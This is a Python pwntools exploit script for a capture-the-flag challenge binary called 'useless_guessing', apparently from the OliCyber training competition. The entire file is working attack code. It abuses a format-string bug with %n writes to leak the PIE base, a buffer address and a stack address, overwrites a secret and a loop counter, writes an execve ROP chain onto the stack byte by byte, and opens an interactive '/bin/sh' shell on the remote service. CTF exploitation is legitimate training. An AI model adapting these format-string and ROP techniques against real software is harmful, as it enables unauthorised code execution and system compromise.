from pwn import *

exe = ELF("./useless_guessing", checksec=True)

context.binary = exe

HOST = "uselessguessing.challs.olicyber.it"
PORT = 38071

gdbscript = """
# b *log_event+99
# b *chall+0x14b
"""

args.REMOTE = True
args.DEBUG = True

ELF.binsh = lambda self: next(self.search(b"/bin/sh\x00"))
ifb = lambda x: int.from_bytes(x, "little")

ru  = lambda *x, **y: r.recvuntil(*x, **y)
rl  = lambda *x, **y: r.recvline(*x, **y)
rc  = lambda *x, **y: r.recv(*x, **y)
rcn = lambda *x, **y: r.recvn(*x, **y)
sla = lambda *x, **y: r.sendlineafter(*x, **y)
sa  = lambda *x, **y: r.sendafter(*x, **y)
sl  = lambda *x, **y: r.sendline(*x, **y)
sn  = lambda *x, **y: r.send(*x, **y)

def conn():
    global r
    if args.REMOTE:
        r = remote(HOST, PORT)
    elif args.DEBUG:
        r = gdb.debug(exe.path, gdbscript)
    else:
        r = process(exe.path)

def overwrite_secret():
    sla(b"you?", b"%25$ln %37$p %25$p %7$p")
    sla(b"secret?", pack(0x1c))

    ru(b"attempt: ")
    leak = rl().decode().split()
    
    exe.address = int(leak[0], 16) - exe.symbols.main - 0x18
    log.success(f"LEAKED PIE BASE: {hex(exe.address)}")

    global buff
    buff = int(leak[1], 16)
    log.success(f"LEAKED BUFF: {hex(buff)}")

    exe.stack = int(leak[2], 16)
    log.success(f"LEAKED STACK: {hex(exe.stack)}")
    
def get_extra_tries():
    off = ((exe.symbols.main + 0x13) & 0xffff) - 0x1f
    
    sla(b"you?", f"%{off}c".encode() \
        + b"%28$hn   " + pack(exe.stack + 0x58))

def loop(binsh = b""):
    off = ((exe.symbols.main + 0x13) & 0xff) - 0x1d
    
    payload = f"%25$ln %{off}c".encode() \
        + b"%29$hhn     " + pack(exe.stack + 0x58)[:7]

    sa(b"you?", payload)
    sla(b"secret?", pack(0x1c) + binsh)

def write_rop():
    rop = ROP(exe)

    rop.rdi = exe.stack + 40
    rop.rax = 0x3b
    rop.rsi = 0
    rop.raw(rop.syscall.address)
    
    print(rop.dump())

    for idx, b in enumerate(rop.chain()[8:]):
        loop()
        
        payload = f"%{(b - 31) & 0xff:03}c".encode() \
            + b"%28$hhn    " + pack(exe.stack + 0x58 + idx + 8)
        
        sla(b"you?", payload)
    
    addr = ifb(rop.chain()[:8])
    loop(b"/bin/sh\x00")
    
    payload = f"%{(addr - 0x1f) & 0xffff : 05}c".encode() \
        + b"%28$hn  " + pack(exe.stack + 0x58)

    sla(b"you?", payload)
    
def main():
    conn()

    overwrite_secret()
    get_extra_tries()
    write_rop()
    
    r.interactive()
    r.close()
    
if __name__ == "__main__":
    main()
